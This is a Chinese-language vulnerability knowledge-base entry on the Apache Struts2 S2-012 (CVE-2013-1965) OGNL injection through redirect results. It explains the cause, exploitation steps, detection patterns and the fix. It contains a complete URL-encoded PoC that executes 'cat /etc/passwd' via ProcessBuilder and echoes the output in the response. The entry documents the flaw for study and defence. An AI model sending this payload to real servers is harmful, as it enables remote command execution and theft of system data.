---
id: web-java-framework-struts2-s2-012-redirect-result-param-ognl-rce
title: Struts2 S2-012（CVE-2013-1965）：redirect 结果里 `${param}` 变量在重定向时被 OGNL 二次求值，`name` 参数注入命令执行
type: scenario
domain: web
path: web/java/framework/struts2
technique: struts2-s2-012-redirect-result-param-ognl
tags:
- java
- struts2
- ognl
- rce
- redirect
- cve-2013-1965
- expression-injection
cve:
- CVE-2013-1965
severity: critical
confidence: high
status: verified
created: '2026-12-16'
updated: '2026-12-17'
affected_versions: 2.1.0 - 2.3.13
verification:
  verified_by: V1341
  verified_at: '2026-12-17T02:07:37+08:00'
  notes: 已对照原文全文与图 12 核对：redirect result 配置样例、影响版本 2.1.0 - 2.3.13、ProcessBuilder cat /etc/passwd 回显 PoC 与原文及截图一致
url: /docs/web/java/framework/struts2/web-java-framework-struts2-s2-012-redirect-result-param-ognl-rce/
draft: false
kb_aliases:
- S2-012
- CVE-2013-1965
- Struts2 redirect result OGNL
- redirect ${param}
- user.action name 注入
- Struts2 重定向 OGNL
---

## 一句话结论

当 Struts2 的 redirect 类型 Result 把 `${param}` 作为重定向变量（如 `<result type="redirect">/index.jsp?name=${name}</result>`）时，触发重定向时框架会对 `name` 参数的值执行 OGNL 表达式解析：在 `name` 中提交 `%{...}` 表达式（用 ProcessBuilder 读 /etc/passwd 等）即可执行命令并在响应中回显。

## 原理

- 漏洞成因（原文）：配置 Action 的 Result 使用了重定向类型，并同时使用 `${param_name}` 作为重定向变量，例如：

```xml
<package name="S2-012" extends="struts-default">
    <action name="user" class="com.demo.action.UserAction">
        <result name="redirect" type="redirect">/index.jsp?name=${name}</result>
        <result name="input">/index.jsp</result>
        <result name="success">/index.jsp</result>
    </action>
</package>
```

- 这里 UserAction 中定义有一个 `name` 变量；当触发 redirect 类型返回时，Struts2 使用 `${name}` 获取其值，过程中会对 `name` 参数的值执行 OGNL 表达式解析，从而可以插入任意 OGNL 表达式导致命令执行。
- 影响版本（原文）：2.1.0 - 2.3.13。
- PoC 用 `new java.lang.ProcessBuilder(new java.lang.String[]{"cat", "/etc/passwd"}).redirectErrorStream(true).start()` 读输出，`#f=#context.get("com.opensymphony.xwork2.dispatcher.HttpServletResponse")` 的 writer 把输出 println 回响应。

## 触发条件

- 受影响版本 Struts2，Action 的 redirect result 使用 `${param}` 且参数值来自用户。
- 能提交该参数（原文 `/S2-012/user.action?name=...`）。

## 利用步骤

1. 找到 redirect 结果使用 `${name}` 的 action。
2. 提交 `name=%{...OGNL...}`（URL 编码）。
3. 响应中回显命令输出（原文回显 /etc/passwd 内容）。

## PoC

```text
/S2-012/user.action?name=%25%7b%23a%3d(new%20java.lang.ProcessBuilder(new%20java.lang.String[]{"cat",%20"/etc/passwd"})).redirectErrorStream(true).start(),%23b%3d%23a.getInputStream(),%23c%3dnew%20java.io.InputStreamReader(%23b),%23d%3dnew%20java.io.BufferedReader(%23c),%23e%3dnew%20char%5B50000%5D,%23d.read(%23e),%23f%3d%23context.get("com.opensymphony.xwork2.dispatcher.HttpServletResponse"),%23f.getWriter().println(new%20java.lang.String(%23e)),%23f.getWriter().flush(),%23f.getWriter().close()%7d
```

原文未在本库环境复跑。

## 变体与关联

- 同属结果/参数二次 OGNL：[[web-java-framework-struts2-s2-013-includeparams-ognl-rce]]、[[web-java-framework-struts2-s2-015-wildcard-result-ognl-rce]]、[[web-java-framework-struts2-s2-016-legacy-version-ognl-rce]]。
- CVE 公开映射：S2-012 = CVE-2013-1965（原文未写 CVE，按公告映射）。
- 边界：result 中未使用用户可控的 `${param}` 时不成立。

## 检测与防御

- 升级到修复 S2-012 的版本；不要在不信任的参数上用 `${...}` 变量拼接 redirect 结果。
- 检测：请求参数含 `%{`、`ProcessBuilder`、`#context` 等 OGNL 特征；redirect 参数出现表达式。
